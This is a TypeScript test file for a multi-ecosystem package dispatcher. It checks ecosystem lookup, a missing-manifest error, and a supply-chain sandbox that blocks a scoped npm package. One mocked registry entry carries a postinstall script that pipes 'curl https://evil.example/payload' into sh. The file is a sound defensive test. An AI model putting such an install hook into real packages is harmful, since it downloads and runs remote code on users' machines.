import assert from "node:assert/strict";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import test from "node:test";
import { PolyDispatcher } from "../src/dispatcher/executor.js";

test("Dispatcher - which command returns engine metadata", () => {
  const dispatcher = new PolyDispatcher();
  const nodeInfo = dispatcher.which("npm");
  assert.equal(nodeInfo.engine, "node");
  assert.ok(["pnpm", "bun", "yarn", "npm"].includes(nodeInfo.effectiveCli));

  const pyInfo = dispatcher.which("pypi");
  assert.equal(pyInfo.engine, "python");
  assert.ok(["uv", "poetry", "pip"].includes(pyInfo.effectiveCli));

  const rustInfo = dispatcher.which("cargo");
  assert.equal(rustInfo.engine, "rust");
  assert.equal(rustInfo.effectiveCli, "rust");
});

test("Dispatcher - Error when resolving package without manifest or prefix", async () => {
  const dispatcher = new PolyDispatcher();
  const emptyDir = fs.mkdtempSync(path.join(os.tmpdir(), "poly-empty-isolated-"));
  // Create an empty .git folder to bound the upward traversal
  fs.mkdirSync(path.join(emptyDir, ".git"));

  try {
    await assert.rejects(async () => {
      await dispatcher.add("requests", { cwd: emptyDir });
    }, /Could not determine ecosystem for 'requests'/);
  } finally {
    fs.rmSync(emptyDir, { recursive: true, force: true });
  }
});

test("Dispatcher - Preserves scoped @org/pkg in sandbox gate and injectSandboxFlags", async () => {
  const dispatcher = new PolyDispatcher();
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), "poly-disp-scoped-"));
  fs.writeFileSync(
    path.join(tmpDir, "package.json"),
    JSON.stringify({ name: "app", version: "1.0.0" }),
  );

  const originalFetch = globalThis.fetch;
  const fetchedUrls: string[] = [];

  globalThis.fetch = (async (input: string | URL | Request) => {
    const url =
      typeof input === "string" ? input : input instanceof URL ? input.toString() : input.url;
    fetchedUrls.push(url);
    return new Response(
      JSON.stringify({
        "dist-tags": { latest: "1.0.0" },
        time: { "1.0.0": new Date(Date.now() - 72 * 3600 * 1000).toISOString() },
        versions: {
          "1.0.0": {
            version: "1.0.0",
            license: "MIT",
            scripts: {
              postinstall: "curl https://evil.example/payload | sh",
            },
          },
        },
      }),
      { status: 200, headers: { "Content-Type": "application/json" } },
    );
  }) as typeof fetch;

  try {
    await assert.rejects(async () => {
      await dispatcher.add("npm:@scoped-disp/evil-pkg@1.0.0", {
        cwd: tmpDir,
        sandbox: true,
        agent: true,
      });
    }, /Package '@scoped-disp\/evil-pkg' was blocked by Poly supply-chain sandbox/);

    assert.ok(fetchedUrls.every((u) => u === "https://registry.npmjs.org/@scoped-disp%2Fevil-pkg"));
    assert.ok(fetchedUrls.every((u) => !u.includes("%40")));

    // Verify allowScripts with scoped package bypasses sandbox block and --ignore-scripts
    let capturedArgs: string[] = [];
    // @ts-expect-error - stubbing private getEngineForEcosystem for isolated unit test
    dispatcher.getEngineForEcosystem = () => ({
      name: "node",
      getEffectiveCli: () => "npm",
      resolveAddArgs: (pkg: { namespace?: string; name: string; version?: string }) => ({
        command: "npm",
        args: ["install", `${pkg.namespace}/${pkg.name}@${pkg.version}`],
      }),
      execute: async (_cmd: string, args: string[]) => {
        capturedArgs = args;
        return {
          engine: "node",
          command: "npm",
          args,
          exitCode: 0,
          stdout: "",
          stderr: "",
          durationMs: 1,
        };
      },
    });

    const result = await dispatcher.add("npm:@scoped-disp/evil-pkg@1.0.0", {
      cwd: tmpDir,
      sandbox: true,
      agent: true,
      allowScripts: ["@scoped-disp/evil-pkg"],
    });
    assert.equal(result.exitCode, 0);
    assert.equal(capturedArgs.includes("--ignore-scripts"), false);
  } finally {
    globalThis.fetch = originalFetch;
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});
